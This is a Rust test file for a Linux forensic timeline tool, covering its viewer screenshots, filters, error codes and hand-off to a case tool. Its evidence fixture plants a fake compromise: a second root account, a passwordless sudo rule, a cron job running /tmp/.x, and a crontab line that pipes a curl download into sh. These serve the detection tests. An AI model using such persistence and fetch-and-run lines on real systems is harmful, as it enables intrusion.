    refused(&["--ui", "--ui-timeline", s(&t), "--ui-renderer", "picture", "--ui-shot", s(&d.join("no-folder").join("x.png")), "--ui-shot-after", "0"], 3, ErrorCode::WindowShotWrite);
}

#[cfg(not(feature = "ui"))]
#[test]
fn a_build_without_the_window_says_so_and_keeps_the_tables() {
    let d = dir("no_window");
    let t = timeline(&d, "t.csv", 10);
    refused(&["--ui", "--ui-timeline", s(&t)], 1, ErrorCode::WindowNotBuilt);
    assert_eq!(rows_of(&run(&["-q", "--ui-timeline", s(&t), "--filter-out", "-"])).len(), 10);
}

// ------------------------------------------------------------------ the pictures

#[cfg(feature = "ui")]
fn png_size(p: &Path) -> (u32, u32) {
    let b = std::fs::read(p).unwrap();
    assert_eq!(&b[..8], b"\x89PNG\r\n\x1a\n", "{} is a PNG", p.display());
    (u32::from_be_bytes([b[16], b[17], b[18], b[19]]), u32::from_be_bytes([b[20], b[21], b[22], b[23]]))
}

#[cfg(feature = "ui")]
#[test]
fn the_window_is_drawn_into_a_picture_with_no_screen_view_by_view() {
    let d = dir("pictures");
    let t = timeline(&d, "t.csv", 300);
    for (name, extra) in [
        ("timeline", vec!["--ui-row", "5"]),
        ("files", vec!["--ui-view", "files"]),
        ("folders", vec!["--ui-view", "files", "--files-depth", "2"]),
        ("areas", vec!["--ui-view", "areas"]),
        ("rules", vec!["--ui-view", "rules"]),
        ("users", vec!["--ui-view", "users"]),
        ("filtered", vec!["--ui-filter", "hunt=flagged", "--ui-from", "2026-11-03 01:00", "--ui-newest-first", "--ui-columns", "all"]),
        ("none", vec!["--ui-filter", "nothing-has-this-name"]),
        ("shortcuts", vec!["--ui-shortcuts"]),
    ] {
        for (size, scale, pixels) in [("1280x720", "1", (1280, 720)), ("1500x940", "1", (1500, 940)), ("1920x1080", "2", (3840, 2160))] {
            let png = d.join(format!("{name}-{size}.png"));
            let mut args = vec!["-q", "--ui", "--ui-timeline", s(&t), "--ui-renderer", "picture", "--ui-shot", s(&png), "--ui-shot-after", "0.1", "--ui-shot-size", size, "--ui-shot-scale", scale];
            args.extend(&extra);
            let o = run(&args);
            assert!(o.status.success(), "{name} {size}: {}", err(&o));
            assert_eq!(png_size(&png), pixels, "{name}");
            assert!(std::fs::metadata(&png).unwrap().len() > 15_000, "{name} {size}: a picture with something drawn in it");
        }
    }
    // with no timeline: the window that says how to open one
    let png = d.join("empty.png");
    let o = run(&["-q", "--ui", "--ui-renderer", "picture", "--ui-shot", s(&png), "--ui-shot-after", "0.1"]);
    assert!(o.status.success(), "{}", err(&o));
    assert_eq!(png_size(&png), (1500, 940));
}

#[cfg(feature = "ui")]
#[test]
fn the_window_opens_on_the_rows_agentc00pr_names() {
    // what agentc00pr runs: --ui --ui-timeline <CSV> --ui-events-file <FILE>
    let d = dir("from_agent");
    let t = timeline(&d, "t.csv", 60);
    let rows = d.join("agentc00pr-etcdump-events-1-1.txt");
    std::fs::write(&rows, "2026-11-03 00:07:00,var/spool/key0007.svc,ExecStart,SRV01,etc:ssh,position=7 | line=1 | file_modified=2026-11-03T00:00:00Z\n2026-11-03 00:13:00.000000,var/spool/key0013.svc,ExecStart,SRV01,etc:systemd:deleted,position=13 | line=1 | file_modified=2026-11-03T00:00:00Z\n").unwrap();
    let png = d.join("named.png");
    let o = bin().args(["--ui", "--ui-timeline", s(&t), "--ui-events-file", s(&rows), "--ui-renderer", "picture", "--ui-shot", s(&png), "--ui-shot-after", "0.1"]).env("AGENTC00PR_CASE", s(&d)).output().unwrap();
    assert!(o.status.success(), "{}", err(&o));
    assert_eq!(png_size(&png), (1500, 940));
    // the same rows, with no window, are those two
    let o = run(&["-q", "--ui-timeline", s(&t), "--ui-events-file", s(&rows), "--filter-out", "-"]);
    assert_eq!(out(&o), format!("{HEADER}\n{}\n{}\n", line(7), line(13)));
}

// ------------------------------------------------------------------ agentc00pr

/// A program that stands in for agentc00pr: it records its arguments, a line a call, and
/// then does what `script` says.
#[cfg(unix)]
fn stand_in(dir: &Path, script: &str) -> (PathBuf, PathBuf) {
    use std::os::unix::fs::PermissionsExt;
    let bin_dir = dir.join("bin");
    std::fs::create_dir_all(&bin_dir).unwrap();
    let exe = bin_dir.join("agentc00pr");
    let log = dir.join("calls.log");
    std::fs::write(&exe, format!("#!/bin/sh\necho \"$@\" >> '{}'\n{script}\n", log.display())).unwrap();
    std::fs::set_permissions(&exe, std::fs::Permissions::from_mode(0o755)).unwrap();
    (exe, log)
}

#[cfg(unix)]
fn wait_for_lines(log: &Path, n: usize) -> Vec<String> {
    let end = std::time::Instant::now() + std::time::Duration::from_secs(20);
    loop {
        let lines: Vec<String> = std::fs::read_to_string(log).unwrap_or_default().lines().map(str::to_string).collect();
        if lines.len() >= n {
            return lines;
        }
        assert!(std::time::Instant::now() < end, "agentc00pr was called {} time(s), not {n}: {lines:?}", lines.len());
        std::thread::sleep(std::time::Duration::from_millis(20));
    }
}

#[cfg(unix)]
#[test]
fn a_timeline_is_taken_to_agentc00pr_from_the_command_line() {
    let d = dir("to_agent");
    let t = timeline(&d, "t.csv", 20);
    let whole = std::fs::canonicalize(&t).unwrap();
    let (exe, log) = stand_in(&d, "exit 0");
    let case = d.join("cases").join("intrusion");
    let o = bin().args(["--ui-timeline", s(&t), "--to-agentc00pr", s(&case), "--agentc00pr-name", "intrusion-2026"]).env("AGENTC00PR_EXE", &exe).output().unwrap();
    assert!(o.status.success(), "{}", err(&o));
    assert!(err(&o).contains("case \"intrusion-2026\" made in"), "{}", err(&o));
    assert!(out(&o).is_empty());
    let calls = wait_for_lines(&log, 2);
    assert_eq!(calls[0], format!("--case {} --new-case intrusion-2026 --add {} --scan", case.display(), whole.display()));
    assert_eq!(calls[1], format!("--case {} --panel investigate --load-all", case.display()));
    // the folder is a case by then: the timeline is added to it, and no case is made
    std::fs::create_dir_all(&case).unwrap();
    std::fs::write(case.join("case.json"), "{}").unwrap();
    let o = bin().args(["-q", "--ui-timeline", s(&t), "--to-agentc00pr", s(&case)]).env("AGENTC00PR_EXE", &exe).output().unwrap();
    assert!(o.status.success(), "{}", err(&o));
    assert!(err(&o).is_empty(), "quiet: {}", err(&o));
    let calls = wait_for_lines(&log, 4);
    assert_eq!(calls[2], format!("--case {} --add {} --scan", case.display(), whole.display()));
    // a timeline that lies in the case already is not added again
    let inside = timeline(&case, "inside.csv", 5);
    let o = bin().args(["--ui-timeline", s(&inside), "--to-agentc00pr", s(&case)]).env("AGENTC00PR_EXE", &exe).output().unwrap();
    assert!(o.status.success(), "{}", err(&o));
    assert!(err(&o).contains("already has the timeline"), "{}", err(&o));
    let calls = wait_for_lines(&log, 5);
    assert_eq!(calls.len(), 5, "only the call that opens it: {calls:?}");
    assert_eq!(calls[4], format!("--case {} --panel investigate --load-all", case.display()));
    // the case the timeline was taken to is remembered with it, in its one file: the window offers it
    // the next time. A timeline inside the case needs no such note, and nothing is left next to it
    let kept: serde_json::Value = serde_json::from_str(&std::fs::read_to_string(d.join("t.etcdump")).unwrap()).unwrap();
    assert_eq!(kept["agentc00pr"]["case"], s(&case), "{kept}");
    assert_eq!(kept["timeline"], "t.csv");
    let part = out(&run(&["--state", s(&t), "--state-part", "agentc00pr"]));
    assert!(part.contains(s(&case)), "{part}");
    let mut beside: Vec<String> = std::fs::read_dir(&case).unwrap().map(|e| e.unwrap().file_name().to_string_lossy().to_string()).collect();
    beside.sort();
    assert_eq!(beside, ["case.json", "inside.csv"], "nothing written for the timeline inside the case");
}

#[cfg(unix)]
#[test]
fn agentc00pr_is_found_on_the_path_when_no_variable_names_it() {
    let d = dir("agent_path");
    let t = timeline(&d, "t.csv", 5);
    let (exe, log) = stand_in(&d, "exit 0");
    let o = bin().args(["-q", "--ui-timeline", s(&t), "--to-agentc00pr", s(&d.join("case"))]).env("PATH", exe.parent().unwrap()).output().unwrap();
    assert!(o.status.success(), "{}", err(&o));
    wait_for_lines(&log, 2);
}

#[test]
fn an_agentc00pr_that_is_nowhere_is_agent_not_found() {
    let d = dir("agent_nowhere");
    let t = timeline(&d, "t.csv", 5);
    let empty = d.join("empty-path");
    std::fs::create_dir_all(&empty).unwrap();
    let o = bin().args(["--ui-timeline", s(&t), "--to-agentc00pr", s(&d.join("case"))]).env("PATH", &empty).output().unwrap();
    assert_eq!(o.status.code(), Some(1), "{}", err(&o));
    assert!(err(&o).starts_with("ED800_AGENT_NOT_FOUND: ") && err(&o).contains("AGENTC00PR_EXE"), "{}", err(&o));
    // a variable that names something that is not there is no better
    let o = bin().args(["--ui-timeline", s(&t), "--to-agentc00pr", s(&d.join("case"))]).env("PATH", &empty).env("AGENTC00PR_EXE", d.join("no-such")).output().unwrap();
    assert!(err(&o).starts_with("ED800_AGENT_NOT_FOUND: "), "{}", err(&o));
}

#[cfg(unix)]
#[test]
fn what_agentc00pr_answers_is_said_with_its_code() {
    let d = dir("agent_answers");
    let t = timeline(&d, "t.csv", 5);
    let case = d.join("case");
    let with = |script: &str, tag: &str| {
        let sub = d.join(tag);
        std::fs::create_dir_all(&sub).unwrap();
        let (exe, _) = stand_in(&sub, script);
        bin().args(["--ui-timeline", s(&t), "--to-agentc00pr", s(&case)]).env("AGENTC00PR_EXE", &exe).output().unwrap()
    };
    let o = with("echo 'error: the case was made by a newer agentc00pr' >&2\nexit 2", "refused");
    assert_eq!(o.status.code(), Some(1));
    assert!(err(&o).starts_with("ED802_AGENT_REFUSED: ") && err(&o).contains("the case was made by a newer agentc00pr"), "{}", err(&o));
    let o = with("echo 'the case is being processed by the window: add it from there'\nexit 1", "elsewhere");
    assert_eq!(o.status.code(), Some(1));
    assert!(err(&o).starts_with("ED803_AGENT_CASE_OPEN_ELSEWHERE: "), "{}", err(&o));
    // a file that is no program
    let not_a_program = d.join("agentc00pr-data");
    std::fs::write(&not_a_program, "not a program").unwrap();
    let o = bin().args(["--ui-timeline", s(&t), "--to-agentc00pr", s(&case)]).env("AGENTC00PR_EXE", &not_a_program).output().unwrap();
    assert_eq!(o.status.code(), Some(1));
    assert!(err(&o).starts_with("ED801_AGENT_START_FAILED: "), "{}", err(&o));
}

#[test]
fn what_is_wrong_with_a_hand_over_is_said_before_agentc00pr_is_looked_for() {
    let d = dir("agent_wrong");
    let t = timeline(&d, "t.csv", 5);
    let a_file = d.join("a-file");
    std::fs::write(&a_file, "x").unwrap();
    refused(&["--ui-timeline", s(&t), "--to-agentc00pr", s(&a_file)], 2, ErrorCode::AgentFolderIsFile);
    refused(&["--ui-timeline", s(&d.join("nothing.csv")), "--to-agentc00pr", s(&d.join("case"))], 1, ErrorCode::AgentTimelineMissing);
    refused(&["--to-agentc00pr", s(&d.join("case"))], 2, ErrorCode::TableNoneGiven);
    // a file that is no timeline of etcdump does not go into a case
    let other = d.join("other.csv");
    std::fs::write(&other, "name,value\nx,1\n").unwrap();
    refused(&["--ui-timeline", s(&other), "--to-agentc00pr", s(&d.join("case"))], 1, ErrorCode::TableColumnCount);
}

#[cfg(unix)]
#[test]
fn a_new_case_in_a_folder_with_no_name_is_agent_case_name() {
    let d = dir("agent_name");
    let t = timeline(&d, "t.csv", 5);
    let (exe, log) = stand_in(&d, "exit 0");
    // the root has no name to give a case, and none was given
    let o = bin().args(["--ui-timeline", s(&t), "--to-agentc00pr", "/"]).env("AGENTC00PR_EXE", &exe).output().unwrap();
    assert_eq!(o.status.code(), Some(2), "{}", err(&o));
    assert!(err(&o).starts_with("ED805_AGENT_CASE_NAME: ") && err(&o).contains("--agentc00pr-name"), "{}", err(&o));
    assert!(!log.exists(), "agentc00pr was not called");
}

// ------------------------------------------------------------------ the codes

/// The text of the tests of this crate: this file, the tests of the window, and what
/// follows `#[cfg(test)]` in each source file.
fn test_sources() -> String {
    let root = Path::new(env!("CARGO_MANIFEST_DIR"));
    let mut text = String::new();
    let mut stack = vec![root.join("src"), root.join("tests")];
    while let Some(dir) = stack.pop() {
        for entry in std::fs::read_dir(&dir).unwrap().flatten() {
            let p = entry.path();
            if p.is_dir() {
                stack.push(p);
            } else if p.extension().is_some_and(|e| e == "rs") {
                let s = std::fs::read_to_string(&p).unwrap();
                let in_tests = p.starts_with(root.join("tests")) || p.file_name().is_some_and(|n| n == "tests.rs");
                // err.rs lists every code by name: only its tests count
                text.push_str(if in_tests { &s } else { s.split_once("#[cfg(test)]").map_or("", |(_, t)| t) });
            }
        }
    }
    text
}

#[test]
fn every_code_of_the_window_and_the_tables_is_documented_and_has_a_test() {
    assert_eq!(ErrorCode::ALL.len(), 84);
    let root = Path::new(env!("CARGO_MANIFEST_DIR"));
    let doc = std::fs::read_to_string(root.join("docs").join("codes.md")).unwrap();
    let page = std::fs::read_to_string(root.join("docs").join("window.md")).unwrap();
    let tests = test_sources();
    let mut seen = std::collections::HashSet::new();
    let mut untested = Vec::new();
    for code in ErrorCode::ALL {
        let c = code.code();
        let id = c.to_string();
        assert!((730..=879).contains(&c.id), "{id}");
        assert!(seen.insert(c.id), "{id}: the number is used twice");
        assert_eq!(id, format!("ED{}_{}", c.id, c.name));
        assert!(c.help.len() > 20 && !c.help.ends_with('.'), "{id}: {}", c.help);
        assert!(doc.contains(&id), "docs/codes.md does not have {id}");
        assert!(page.contains(&format!("ED{}", c.id)), "docs/window.md does not list ED{}", c.id);
        if !tests.contains(&format!("ErrorCode::{code:?}")) && !tests.contains(&id) {
            untested.push(id);
        }
    }
    assert!(untested.is_empty(), "no test provokes: {untested:?}");
    // the families keep to their ranges
    for (family, range) in [("TABLE_", 730..=759u16), ("FILTER_", 760..=779), ("MARKS_", 780..=799), ("AGENT_", 800..=819), ("WINDOW_", 820..=839), ("EXPORT_", 840..=859), ("STATE_", 860..=879)] {
        let of: Vec<_> = ErrorCode::ALL.iter().map(|c| c.code()).filter(|c| c.name.starts_with(family)).collect();
        assert!(!of.is_empty() && of.iter().all(|c| range.contains(&c.id)), "{family}");
    }
}

#[test]
fn the_page_of_the_window_names_every_option_and_the_readme_points_to_it() {
    let root = Path::new(env!("CARGO_MANIFEST_DIR"));
    let page = std::fs::read_to_string(root.join("docs").join("window.md")).unwrap();
    for option in OURS {
        assert!(page.contains(&format!("`--{option}")), "docs/window.md does not name --{option}");
    }
    assert!(page.contains("TIME,PATH,KEY,COMPUTER,ARTIFACT,DETAIL"));
    // the repository keeps no changelog: what the window adds is told in the README
    let readme = std::fs::read_to_string(root.join("README.md")).unwrap();
    assert!(readme.contains("docs/window.md") && readme.contains("etcdump --ui --ui-timeline"));
    assert!(!root.join("CHANGELOG.md").exists(), "a changelog was added: the notes of the window go there too");
}

fn put(root: &Path, rel: &str, text: &str) {
    let p = root.join(rel);
    std::fs::create_dir_all(p.parent().unwrap()).unwrap();
    std::fs::write(p, text).unwrap();
}

/// The root of a Linux machine made for the test, as a folder a triage would leave: its
/// name, three accounts (one of them a second root), a sudo rule, two cron jobs, a unit
/// and a key.
fn evidence(dir: &Path) -> PathBuf {
    let root = dir.join("web01");
    put(&root, "etc/hostname", "web01\n");
    put(&root, "etc/passwd", "root:x:0:0:root:/root:/bin/bash\nalice:x:1000:1000::/home/alice:/bin/bash\ntoor:x:0:0::/root:/bin/bash\n");
    put(&root, "etc/sudoers.d/x", "toor ALL=(ALL) NOPASSWD: ALL\n");
    put(&root, "etc/crontab", "* * * * * root /tmp/.x\n");
    put(&root, "etc/systemd/system/sync.service", "[Service]\nExecStart=/usr/local/bin/sync --daemon\n[Install]\nWantedBy=multi-user.target\n");
    put(&root, "home/alice/.ssh/authorized_keys", "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIexample alice@example.com\n");
    put(&root, "var/spool/cron/crontabs/alice", "*/5 * * * * curl -s http://example.com/x | sh\n");
    root
}

#[test]
fn what_etcdump_writes_from_evidence_is_a_timeline_every_table_option_reads() {
    let d = dir("evidence_still");
    let root = evidence(&d);
    let folder = d.join("out");
    let o = run(&["-q", "-d", s(&root), "-o", s(&folder)]);
    assert!(o.status.success(), "{}", err(&o));
    let csv = folder.join("timeline.csv");
    let text = std::fs::read_to_string(&csv).unwrap();
    assert!(text.starts_with(HEADER), "{text}");
    assert_eq!(text.lines().count(), 11, "{text}");
    let o = run(&["-q", "--ui-timeline", s(&csv), "--filter-out", "-"]);
    assert!(o.status.success(), "{}", err(&o));
    assert_eq!(out(&o), text, "every row of it passes, byte for byte");
    let rows = |filter: &str| rows_of(&run(&["-q", "--ui-timeline", s(&csv), "--ui-filter", filter, "--filter-out", "-"]));
    // a file by its path, a folder and what is under it, an area
    assert_eq!(rows("path=etc/passwd").len(), 3);
    let unit = rows("path^etc/systemd");
    assert!(unit.len() == 2 && unit.iter().all(|l| l.contains("\"systemd\",\"etc/systemd/system/sync.service\"")), "{unit:?}");
    assert_eq!(rows("area=cron").len(), 2);
    assert_eq!(rows("wantedby").len(), 1, "a word alone is looked for in the key too");
    assert_eq!(rows("user=alice").len(), 3, "its account, its key and its crontab");
    // what the hunt said of them, by rule, severity and technique
    assert_eq!(rows("rule=LNX-UID0-ACCOUNT").len(), 1);
    assert_eq!(rows("severity=high").len(), 3, "the second root and the two cron jobs");
    assert_eq!(rows("technique=T1053.003").len(), 2);
    assert_eq!(rows("hunt=flagged").len(), 4);
    // the summaries of it: the rule of each finding, each area, each account, each file
    let o = run(&["-q", "--ui-timeline", s(&csv), "--rules-out", "-"]);
    let rules = rows_of(&o);
    assert_eq!(rules.len(), 5, "{rules:?}");
    assert!(rules.iter().any(|l| l.starts_with("LNX-SUDO-NOPASSWD-ALL,medium,T1548.003,1,1,1,1,0,0,")), "{rules:?}");
    let areas = rows_of(&run(&["-q", "--ui-timeline", s(&csv), "--areas-out", "-"]));
    assert_eq!(areas.len(), 6, "{areas:?}");
    assert!(areas[0].starts_with("web01,accounts,3,1,3,0,1,1,"), "{areas:?}");
    let users = rows_of(&run(&["-q", "--ui-timeline", s(&csv), "--users-out", "-"]));
    assert!(users.len() == 3 && users[0].starts_with("web01,alice,3,3,1,0,1,0,0,1,"), "{users:?}");
    let files = rows_of(&run(&["-q", "--ui-timeline", s(&csv), "--files-out", "-"]));
    assert!(files.len() == 7 && files[0].starts_with("web01,accounts,etc/passwd,3,1,0,1,1,"), "{files:?}");
    // a row is found by the name agentc00pr gives it, and by no other row's
    let o = run(&["-q", "--ui-timeline", s(&csv), "--ui-event", ",etc/crontab,* * * * *,web01,etc:cron,", "--filter-out", "-"]);
    assert_eq!(rows_of(&o), rows("path=etc/crontab"));
    // the folder itself is not the timeline
    refused(&["--ui-timeline", s(&folder), "--filter-out", "-"], 1, ErrorCode::TableIsDirectory);
    // a mark written into it leaves every other byte as etcdump wrote it
    let o = run(&["-q", "--ui-timeline", s(&csv), "--ui-filter", "path=var/spool/cron/crontabs/alice", "--mark", "suspicious", "--note", "not ours"]);
    assert!(o.status.success(), "{}", err(&o));
    let after = std::fs::read_to_string(&csv).unwrap();
    assert_eq!(after.lines().count(), text.lines().count());
    for (a, b) in text.lines().zip(after.lines()) {
        if b.ends_with(",\"suspicious\",\"not ours\"") {
            assert_eq!(b, format!("{},\"suspicious\",\"not ours\"", a.strip_suffix(",,").unwrap()));
        } else {
            assert_eq!(a, b);
        }
    }
    assert_eq!(after.matches("\"suspicious\"").count(), 1);
}

#[test]
fn evidence_with_no_output_folder_is_ed003_and_the_codes_need_none() {
    let d = dir("no_output");
    let root = evidence(&d);
    let o = run(&["-d", s(&root)]);
    assert_eq!(o.status.code(), Some(2), "{}", err(&o));
    assert!(err(&o).contains("ED003_CLI_NO_OUTPUT"), "{}", err(&o));
    assert!(out(&o).is_empty());
    assert_eq!(std::fs::read_dir(&d).unwrap().count(), 1, "nothing was written");
    // what reads no evidence asks for no output folder
    for args in [vec!["--codes"], vec!["--explain", "ED003"], vec!["--help"]] {
        let o = run(&args);
        assert!(o.status.success() && !out(&o).is_empty(), "{args:?}: {}", err(&o));
    }
    assert!(out(&run(&["--explain", "ED003"])).contains("ED003_CLI_NO_OUTPUT"));
}

/// The tests write under the temporary folder of the system and nowhere in the repository:
/// nothing a run of etcdump leaves (a timeline, a table, a picture, what is remembered of
/// a timeline, a temporary file of a writing) is anywhere in the source tree.
#[test]
fn the_tests_leave_nothing_in_the_repository() {
    fn walk(dir: &Path, found: &mut Vec<PathBuf>) {
        for e in std::fs::read_dir(dir).unwrap().flatten() {
            let p = e.path();
            let name = e.file_name().to_string_lossy().to_string();
            if p.is_dir() {
                if !matches!(name.as_str(), "target" | ".git") {
                    walk(&p, found);
                }
                continue;
            }
            let ext = p.extension().map(|x| x.to_string_lossy().to_lowercase()).unwrap_or_default();
            if matches!(ext.as_str(), "csv" | "jsonl" | "png" | "etcdump" | "agentc00pr" | "tmp" | "lock" | "rebuilt") && name != "Cargo.lock" || name == "case.json" || name == "roots.txt" || name == "files.txt" {
                found.push(p);
            }
        }
    }
    let mut found = Vec::new();
    walk(Path::new(env!("CARGO_MANIFEST_DIR")), &mut found);
    assert!(found.is_empty(), "left in the repository: {found:?}");
}
